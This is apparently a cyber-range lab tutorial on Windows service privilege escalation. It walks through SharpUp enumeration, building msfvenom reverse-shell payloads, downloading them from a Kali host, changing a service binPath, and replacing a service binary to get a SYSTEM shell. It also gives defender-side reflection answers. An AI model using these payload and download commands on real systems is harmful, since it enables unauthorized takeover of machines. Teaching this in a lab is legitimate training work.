## **INTRODUCTION**

Service misconfigurations remain a prevalent vector for privilege escalation in Windows environments. This scenario replicates real-world vulnerabilities arising from weak service permissions and insecure executable locations. You will utilize the SharpUp auditing tool to identify these flaws and manually exploit them to elevate privileges from a standard user to NT AUTHORITY\SYSTEM. Mastering these techniques is essential for identifying and remediating persistence mechanisms and escalation paths during security assessments.

> |   |   |
> |---|---|
> ||**Key Point: Service Logic vs. File Integrity**|
> 
> Distinguish between two distinct vectors: **Insecure Service Permissions** allow you to change the configuration of the service (pointing it to a different file), whereas **Insecure Executables** allow you to overwrite the file itself while the configuration remains unchanged.

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.200|rangeadmin|password_CR1|
|Windows|192.168.125.100|Bob|password_B1|

For VPN access steps see the Rules section.

## **Weak Service Permissions**

Services configured with weak Access Control Lists (ACLs) allow unauthorized modification of their configuration parameters. By altering the `binPath` of a service running as SYSTEM, an attacker can redirect execution to a malicious payload.

### Step 1: Enumeration

First, we should open the Windows machine and go to open PowerShell.

To confirm that the user Bob is a normal user just type:

```
whoami /all
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/cc5669aa_bobuser.png)

You can see that user **Bob** is medium mandatory level and is not part of any Administrator group.

To enumerate for Privilege escalation we will use a tool named **SharpUp**.

**NOTE:** The tool location is on the desktop folder named **Priv-EscTool**.

In the PowerShell window and navigate to `cd C:\Users\Bob\Desktop\Priv-EscTool` insert:

```
.\SharpUp.exe audit ModifiableServices
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/30ba3a77_sharpupscan.png)

Auditing for **Modifiable Services** is the SharpUp module to find services that can be modified by us.

As we can see the service `Srv 1` is found to be modifiable.

> |   |   |
> |---|---|
> ||**Easy to Confuse: Service Name vs. Display Name**|
> 
> When reconfiguring services with the `sc` command, you must use the actual **Service Name** (e.g., `Srv 1`), not the **Display Name** you might see in the GUI Services snap-in. These are often different.

### Step 2: Weaponization

Now go to Kali machine and open the terminal tab.

Create a malicious file using msfvenom:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > payload.exe
```

Now in the same tab open the Python server to host the payload:

```
python -m http.server
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/6cc00b0d_createpayload.png)

Open the netcat listener on another terminal tab:

```
nc -nlvp 1234
```

### Step 3: Exploitation

Now let's go to Windows again and in the Powershell window you should create a temp folder:

```
mkdir C:\TempFolder
```

Transfer the payload we hosted on Kali into the Windows temp folder:

```
iwr -Uri http://192.168.125.200:8000/payload.exe -Outfile C:\TempFolder\payload.exe
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/79835119_transfer.png)

Now let's reconfigure the binary path of the vulnerable service on `cmd`:

```
sc config "Srv 1" binPath=C:\TempFolder\payload.exe
```

Verify if the the path has been is updated:

```
sc qc "Srv 1"
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/54bb911a_verifypath.png)

As we see from the image above the path of the service is updated to the payload we uploaded in the temp folder.

> |   |   |
> |---|---|
> ||**Watch out for this: Service State Dependencies**|
> 
> If the service is already in a 'Running' state, the configuration change may queue but not execute your payload immediately. You must ensure the service is stopped (`sc stop "Srv 1"`) before attempting to start it again to trigger the new `binPath`.

Now start the service:

```
sc start "Srv 1"
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/82389fa3_startservice.png)

Go back to the terminal tab in Kali where you started the netcat listener:

```
whoami
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/3e097c3c_gotshell.png)

We got nt authority\system.

> |   |   |
> |---|---|
> ||**Reflection Point:** Why does changing the `binPath` grant SYSTEM privileges, and what specific permission on the service object is required to perform this action?|

_Model Answer: Services often run under the context of the LocalSystem account. If a user has the_ `SERVICE_CHANGE_CONFIG` _permission (or GenericAll), they can modify the path to the executable. When the service restarts, the system executes the new path with the service's original high privileges (SYSTEM)._

Having successfully escalated privileges by modifying a service's configuration, we will now examine a different vulnerability class. While the previous method manipulated the service definition, the next approach targets the integrity of the service executable itself.

# **Weak Service Binary Permissions**

When a service executable resides in a directory with weak write permissions, the binary itself can be replaced. Unlike configuration modification, this attack targets the file system trust, allowing the replacement of legitimate software with a malicious executable that runs when the service starts.

### Step 1: Enumeration

Open another PowerShell tab (close the previous Powershell tab and cmd) and be sure you are in the tool path.

Using the SharpUp tool let's enumerate automatically for **Modifiable Service Binaries**.

```
cd C:\Users\Bob\Desktop\Priv-EscTool


.\SharpUp.exe audit ModifiableServiceBinaries
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/ddc24d9c_auditsrv2.png)

As we can see the tool has found both services since we modified the "Srv 1" now it shows also on this scan, but let's say we would have done this module from the beginning it would show only the "**Srv 2"** service here.

### Step 2: Weaponization

Get on Kali machine and create another malicious file with the same name as the **Service.exe**:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=eth0 LPORT=1234 -f exe > Service.exe
```

Open Python server:

```
python -m http.server
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/b6b37f2b_createvirus.png)

Open netcat listener on another terminal tab:

```
nc -nlvp 1234
```

### Step 3: Exploitation

Now go back to Windows Powershell and transfer the service we hosted on Kali:

```
iwr -Uri http://192.168.125.200:8000/Service.exe -Outfile "C:\Program Files\Srv2\Service.exe"
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/f66dc7d9_servicefailedtranfer.png)

> |   |   |
> |---|---|
> ||**Watch out for this: File Locking**|
> 
> It seems like the transfer didn't happen because the service was started and is running. Windows places a lock on executable files that are currently running, preventing you from overwriting them directly.

To fix this stop the service on the `cmd` window.

```
sc stop "Srv 2"
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/e43096c5_stopservice.png)

The service is stopped, now go back to the Powershell window and transfer the file.

```
iwr -Uri http://192.168.125.200:8000/Service.exe -Outfile "C:\Program Files\Srv2\Service.exe"
```

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/4cda8d62_transfersuccess.png)

As we see the transfer is a success, not showing any error message.

Now on the cmd start the service:

```
sc start "Srv 2"
```

Go back to the terminal tab where you have the listener:

![](https://cdn.cyberranges.com/public/user/665dc5a4d90ab0001b6e6397/531075bc_gotshell2.png)

We got another shell using the Modifiable service binaries method.

> |   |   |
> |---|---|
> ||**Reflection Point:** From a blue team perspective, how would the forensic footprints differ between the first attack (modifying `binPath`) and this attack (replacing the binary)?|

_Model Answer: Modifying the `binPath` leaves traces in Windows Event Logs (System Log, Event ID 7040 for service configuration changes) and the Registry. Replacing the binary changes the file hash, file create/modify timestamps, and may trigger File Integrity Monitoring (FIM) alerts, but does not necessarily generate a specific "Service Config Change" event._

## **CONCLUSION**

In this scenario, you successfully identified and exploited two distinct service vulnerability classes: modifiable service configuration permissions and insecure executable file permissions. By leveraging SharpUp for enumeration and executing manual payload injection, you demonstrated how weak ACLs allow standard users to gain SYSTEM-level access. Recognizing these misconfigurations is critical for securing Windows environments against lateral movement and privilege escalation.

Go ahead and answer the questions provided.